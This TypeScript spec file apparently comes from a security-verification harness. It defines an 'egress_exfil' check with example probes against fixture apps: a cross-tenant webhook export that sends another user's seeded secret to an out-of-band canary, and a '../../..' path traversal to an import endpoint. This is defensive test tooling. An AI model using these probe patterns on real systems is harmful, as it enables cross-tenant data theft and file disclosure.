/** The `egress_exfil` route spec (auto-discovered; `oracle-spec-registry.ts` compiles it at its `menuRank`). */
import type { RouteRow } from '../oracle-spec-row-helpers.ts'
import type { RouteAdmitModes, RouteCanSettle } from '../oracle-module-contract.ts'
import { egressExfilClaimOf, hasSeededVictim, minted } from '../prove-sealed-round-facts.ts'

export const spec: RouteRow = {
  isolation: { kind: 'token_unique' },
  nonAuthz: false,
  effectPlane: 'state',
  proofFamily: 'authz',
  anonControlPolicy: 'none',
  preProbeIntent: 'none',
  menuRank: 170,
  personas: 'cross_tenant',
  route: ['egress_exfil', 'egress_exfil', 'cross_tenant_exfiltration'],
  summary:
    "a's request makes the target send b's seeded secret to a's out-of-band canary; a silent twin does not.",
  note:
    'Two-step webhook (configure, then sync): kovo.control(configure), ' +
    "kovo.control('afterRead', trigger), then kovo.probe(configure, { after: trigger }).",
  modes: [
    {
      spec: 'egress_exfil_webhook egress_exfil | victimCanary oobCanary | victimSetup > control > probe',
      ex: `const s = await kovo.control('victimSetup', () =>
  b.fetch('/fixture-a/notes', { method: 'POST', json: { body: kovo.mint('victimCanary') } }))
const own = await a.fetch('/fixture-a/notes', { method: 'POST', json: { body: 'own note' } })
const exportNote = async r =>
  a.fetch('/fixture-a/export', {
    method: 'POST',
    json: { noteId: (await r.json()).id, webhook: kovo.mint('oobCanary') },
  })
await kovo.control(() => exportNote(own))
await kovo.probe(() => exportNote(s))`,
    },
    {
      // Audit 12 unlock 2: the watched secret is the round's host-planted out-of-root file, never any principal's.
      spec: 'egress_exfil_fs_sentinel fs_sentinel_egress | fsSentinel oobCanary | control > probe',
      personas: 'any',
      ex: `const s = kovo.mint('fsSentinel', { webRoot: '/srv/fixture-c' })
const importFile = source =>
  a.fetch('/fixture-c/import', { method: 'POST', json: { source, notify: kovo.mint('oobCanary') } })
await kovo.control(() => importFile('notes.txt'))
await kovo.probe(() => importFile('../../..' + s.path))`,
    },
  ],
}

/**
 * Universal `kovo-run --prove` candidate: an OOB canary beside a watched secret (the owner's seeded canary, or the host's
 * planted file), sent by both the silent control and the probe. A bare callback is `oob_custody`'s own claim.
 */
export const canSettle: RouteCanSettle = f => egressExfilClaimOf(f) !== null

/** The planted file is the watched secret of a round that seeded no owner canary. */
export const admitModes: RouteAdmitModes = f => [
  {
    mode: !hasSeededVictim(f) && minted(f, 'fsSentinel') ? 'fs_sentinel_egress' : null,
    phase: 'mutates_target',
  },
]
